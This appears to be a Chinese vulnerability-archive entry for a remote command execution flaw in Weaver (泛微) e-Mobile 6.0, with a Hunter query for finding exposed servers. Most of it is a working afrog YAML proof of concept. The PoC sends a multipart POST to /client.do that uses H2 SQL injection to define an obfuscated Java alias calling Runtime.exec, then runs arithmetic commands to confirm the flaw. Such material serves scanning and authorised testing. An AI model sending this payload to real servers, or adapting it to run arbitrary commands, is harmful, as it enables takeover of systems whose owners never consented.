---
title: 'e-mobile-6.0-client-rce: 泛微 e-Mobile 6.0 命令执行'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微e-Mobile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-mobile-6.0-client-rce.yaml
biupoc_url: https://poc.biu.life/ti/NS_PNDdZ_xCBMt9fPXHiw4GediL4gqQWWaXCkiBEO5gjrR7bbGeiB56VrB2w4bg_SzQf5nYvcJ-f9TvgifesVFZWY0kqGZLeXn3afcnF
references:
- https://www.cnblogs.com/pursue-security/p/17672543.html
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-8-5-%E6%B3%9B%E5%BE%AEE-Mobile%206.0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646128046
- https://blog.csdn.net/qq_34780861/article/details/137741376
- https://cn-sec.com/archives/1902646.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile-client.do%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137741311
- https://cn-sec.com/archives/1940961.html
- https://www.ddpoc.com/DVB-2023-4423.html
---

# e-mobile-6.0-client-rce: 泛微 e-Mobile 6.0 命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NS_PNDdZ_xCBMt9fPXHiw4GediL4gqQWWaXCkiBEO5gjrR7bbGeiB56VrB2w4bg_SzQf5nYvcJ-f9TvgifesVFZWY0kqGZLeXn3afcnF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微e-Mobile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微 e-Mobile 6.0 存在命令执行漏洞，攻击者可通过在输入中添加特殊字符或命令来序列欺骗应用程序将其作为有效命令去执行，从而获取服务器的执行权限。hunter: app.name="泛微 e-mobile OA"

## PoC

```yaml
id: e-mobile-6.0-client-rce
info:
  name: 泛微 e-Mobile 6.0 命令执行
  author: TryA9ain
  severity: high
  verified: true
  description: |-
    泛微 e-Mobile 6.0 存在命令执行漏洞，攻击者可通过在输入中添加特殊字符或命令来序列欺骗应用程序将其作为有效命令去执行，从而获取服务器的执行权限。
    hunter: app.name="泛微 e-mobile OA"
  reference:
    - https://mp.weixin.qq.com/s/z-WN2_MTxdk3z4LvchXkXw
  tags: e-Mobile,fanwei
  created: 2023/08/22

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /client.do
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"method\"\r\n\
        \r\n\
        getupload\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"uploadID\"\r\n\
        \r\n\
        1';CREATE ALIAS if not exists MzSNqKsZTagmf AS CONCAT('void e(String cmd) throws java.la','ng.Exception{','Object curren','tRequest = Thre','ad.currentT','hread().getConte','xtClass','Loader().loadC','lass(\"com.caucho.server.dispatch.ServletInvocation\").getMet','hod(\"getContextRequest\").inv','oke(null);java.la','ng.reflect.Field _responseF = currentRequest.getCl','ass().getSuperc','lass().getDeclar','edField(\"_response\");_responseF.setAcce','ssible(true);Object response = _responseF.get(currentRequest);java.la','ng.reflect.Method getWriterM = response.getCl','ass().getMethod(\"getWriter\");java.i','o.Writer writer = (java.i','o.Writer)getWriterM.inv','oke(response);java.ut','il.Scan','ner scan','ner = (new java.util.Scann','er(Runt','ime.getRunt','ime().ex','ec(cmd).getInput','Stream())).useDelimiter(\"\\A\");writer.write(scan','ner.hasNext()?sca','nner.next():\"\");}');CALL MzSNqKsZTagmf('cmd.exe /c set /a 41372*43219');--\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(bytes(string(41372 * 43219)))
  r1:
    request:
      method: POST
      path: /client.do
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"method\"\r\n\
        \r\n\
        getupload\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"uploadID\"\r\n\
        \r\n\
        1';CREATE ALIAS if not exists MzSNqKsZTagmf AS CONCAT('void e(String cmd) throws java.la','ng.Exception{','Object curren','tRequest = Thre','ad.currentT','hread().getConte','xtClass','Loader().loadC','lass(\"com.caucho.server.dispatch.ServletInvocation\").getMet','hod(\"getContextRequest\").inv','oke(null);java.la','ng.reflect.Field _responseF = currentRequest.getCl','ass().getSuperc','lass().getDeclar','edField(\"_response\");_responseF.setAcce','ssible(true);Object response = _responseF.get(currentRequest);java.la','ng.reflect.Method getWriterM = response.getCl','ass().getMethod(\"getWriter\");java.i','o.Writer writer = (java.i','o.Writer)getWriterM.inv','oke(response);java.ut','il.Scan','ner scan','ner = (new java.util.Scann','er(Runt','ime.getRunt','ime().ex','ec(cmd).getInput','Stream())).useDelimiter(\"\\A\");writer.write(scan','ner.hasNext()?sca','nner.next():\"\");}');CALL MzSNqKsZTagmf('expr 41358 \\* 43421');--\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(bytes(string(41358 * 43421)))
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_e-mobile-6-0-client-rce-泛微-e-mobile-6-0-命令执行.yaml`](../../pocs/2025/2025_e-mobile-6-0-client-rce-泛微-e-mobile-6-0-命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-mobile-6.0-client-rce.yaml
- https://www.cnblogs.com/pursue-security/p/17672543.html
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-8-5-%E6%B3%9B%E5%BE%AEE-Mobile%206.0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646128046
- https://blog.csdn.net/qq_34780861/article/details/137741376
- https://cn-sec.com/archives/1902646.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile-client.do%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137741311
- https://cn-sec.com/archives/1940961.html
- https://www.ddpoc.com/DVB-2023-4423.html
